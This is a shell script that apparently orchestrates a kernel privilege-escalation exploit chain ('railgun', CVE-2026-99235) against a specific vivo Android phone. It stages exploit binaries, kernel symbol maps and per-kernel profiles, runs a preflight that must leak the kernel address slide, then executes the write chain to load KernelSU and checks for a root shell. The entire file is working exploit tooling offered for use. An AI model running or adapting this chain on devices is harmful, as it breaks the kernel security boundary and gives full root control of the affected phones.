#!/system/bin/sh
# Railgun manual runner for vivo PD2505 (CVE-2026-99235).
# The engine must be run from a shell (uid 2000), for example:
#   adb shell
#   or a terminal connected through Shizuku.
#
# The engine selects profiles/<release>.txt and maps/<release>.map by uname -r.
#
# Usage:
#   sh manual-root.sh prepare   # copy assets + run read-only preflight
#   sh manual-root.sh run       # run the chain and verify the five checks
#
# Optional environment overrides:
#   SRC=/sdcard/Download/DSH-Go/ek99235-pd2505
#   MGR=com.sukisu.nova
#   KMI=android16-6.12
#   D=/data/local/tmp/ek99235

SRC="${SRC:-/sdcard/Download/DSH-Go/ek99235-pd2505}"
D="${D:-/data/local/tmp/ek99235}"
MGR="${MGR:-com.sukisu.nova}"
KMI="${KMI:-android16-6.12}"
RELEASE="$(uname -r)"
MODE="${1:-prepare}"

fail() {
    echo "ERROR: $*" >&2
    exit 1
}

check_identity() {
    [ "$(id -u)" = "2000" ] || fail "must run as shell (uid 2000); current: $(id)"
    if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
        echo "kernelsu is already loaded; skip the exploit chain."
        echo "Verify instead:"
        echo "  grep '^kernelsu ' /proc/modules"
        echo "  /system/bin/su -c id"
        echo "  getenforce"
        echo "  $D/ksud debug info"
        echo "  cat $D/DONE"
        exit 0
    fi
}

prepare() {
    [ -f "$SRC/profiles/$RELEASE.txt" ] || fail "no profile for $RELEASE in $SRC/profiles"
    [ -f "$SRC/maps/$RELEASE.map" ] || fail "no System.map for $RELEASE in $SRC/maps"
    for f in railgun ksud_bind ksud_from_manager.sh chain.sh run.sh check_uhid.sh; do
        [ -f "$SRC/$f" ] || fail "missing $SRC/$f"
    done
    mkdir -p "$D" "$D/profiles" "$D/maps" || fail "cannot create $D"
    rm -f "$D/System.map" "$D/profile-6.12.81.txt" "$D/profile.txt"
    cp -f "$SRC/railgun" "$SRC/ksud_bind" "$SRC/ksud_from_manager.sh" \
          "$SRC/chain.sh" "$SRC/run.sh" "$SRC/check_uhid.sh" "$D/" || fail "copy failed"
    cp -f "$SRC"/profiles/*.txt "$D/profiles/" || fail "copy profiles failed"
    cp -f "$SRC"/maps/*.map "$D/maps/" || fail "copy maps failed"
    chmod 755 "$D/railgun" "$D/ksud_bind" "$D/ksud_from_manager.sh" "$D/chain.sh" \
              "$D/run.sh" "$D/check_uhid.sh" || fail "chmod failed"
    chmod 644 "$D"/profiles/*.txt "$D"/maps/*.map || fail "chmod failed"

    echo "== check_uhid.sh =="
    echo "Note: this must be a clean boot; if you already tried the chain on this boot, reboot first."
    CHECK="$(D="$D" sh "$D/check_uhid.sh" 2>&1)"
    RC=$?
    printf '%s\n' "$CHECK"
    if [ "$RC" -ne 0 ]; then
        echo "WARN: check_uhid.sh exit=$RC (continuing only if SLIDE is present)"
    fi
    case "$CHECK" in
        *SLIDE=0x*)
            ;;
        *)
            fail "no SLIDE in preflight. Reboot to a clean boot and retry; do not run the write chain."
            ;;
    esac
    echo "Preflight OK."
    echo "Next: sh $0 run"
}

verify() {
    PASS=1

    if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
        echo "[OK] /proc/modules contains kernelsu"
    else
        echo "[FAIL] /proc/modules missing kernelsu"
        PASS=0
    fi

    SU_OUT="$(/system/bin/su -c id 2>&1)"
    echo "su output: $SU_OUT"
    if printf '%s\n' "$SU_OUT" | grep -q 'uid=0(root)' &&
       printf '%s\n' "$SU_OUT" | grep -q 'context=u:r:ksu:s0'; then
        echo "[OK] su output contains uid=0(root) and context=u:r:ksu:s0"
    else
        echo "[FAIL] su output does not satisfy the check"
        PASS=0
    fi

    ENFORCE="$(getenforce 2>&1)"
    echo "getenforce: $ENFORCE"
    if [ "$ENFORCE" = "Enforcing" ]; then
        echo "[OK] SELinux is Enforcing"
    else
        echo "[FAIL] SELinux is not Enforcing"
        PASS=0
    fi

    KSUD_OUT="$("$D/ksud" debug info 2>&1)"
    printf '%s\n' "$KSUD_OUT"
    if printf '%s\n' "$KSUD_OUT" | grep -q 'lkm: true' &&
       printf '%s\n' "$KSUD_OUT" | grep -q 'runtime_mode: late-load'; then
        echo "[OK] ksud debug info contains lkm: true and runtime_mode: late-load"
    else
        echo "[FAIL] ksud debug info does not satisfy the check"
        PASS=0
    fi

    DONE_VALUE="$(cat "$D/DONE" 2>/dev/null | tr -d ' \r\n')"
    echo "DONE: ${DONE_VALUE:-'(missing)'}"
    if [ "$DONE_VALUE" = "ok" ]; then
        echo "[OK] DONE=ok"
    else
        echo "[FAIL] DONE is not ok"
        PASS=0
    fi

    if grep -q 'PARKING' "$D/run.log" 2>/dev/null; then
        echo "WARN: PARKING is present; do NOT kill railgun or delete $D. Reboot."
    elif grep -q 'RECLAIM=ok' "$D/run.log" 2>/dev/null; then
        echo "[OK] RECLAIM=ok; railgun should have exited and KSU now provides root."
        echo "Optional cleanup: ps -A -o NAME | grep '[r]ailgun' && echo still-running"
        echo "                  rm -rf $D   # only if no railgun process is running"
    else
        echo "NOTE: neither RECLAIM=ok nor PARKING was seen in run.log yet."
        echo "Keep the device on and inspect: tail -n 50 $D/run.log"
    fi

    if [ "$PASS" = "1" ]; then
        echo "RESULT: SUCCESS (all five checks passed)"
    else
        echo "RESULT: FAILED"
    fi
}

run_chain() {
    [ -x "$D/railgun" ] || fail "engine not prepared; run 'sh $0 prepare' first"
    D="$D" MGR="$MGR" KMI="$KMI" sh "$D/run.sh" || fail "run.sh launch failed"

    i=0
    while [ ! -s "$D/DONE" ] && [ "$i" -lt 180 ]; do
        sleep 1
        i=$((i + 1))
    done

    DONE_NOW="$(cat "$D/DONE" 2>/dev/null | tr -d ' \r\n')"
    if [ "$DONE_NOW" != "ok" ]; then
        echo "DONE is '${DONE_NOW:-missing}' after waiting."
    fi

    if [ "$DONE_NOW" = "ok" ]; then
        i=0
        while [ "$i" -lt 30 ]; do
            grep -q 'RECLAIM=ok' "$D/run.log" 2>/dev/null && break
            grep -q 'PARKING' "$D/run.log" 2>/dev/null && break
            sleep 1
            i=$((i + 1))
        done
    fi

    echo "== run.log tail =="
    tail -n 40 "$D/run.log" 2>/dev/null
    echo "== chain.log tail =="
    tail -n 20 "$D/chain.log" 2>/dev/null
    echo "== verification =="
    verify
    if [ "$PASS" != "1" ]; then
        exit 1
    fi
}

check_identity

case "$MODE" in
    prepare)
        prepare
        ;;
    run)
        run_chain
        ;;
    *)
        echo "Usage: sh $0 [prepare|run]" >&2
        exit 2
        ;;
esac
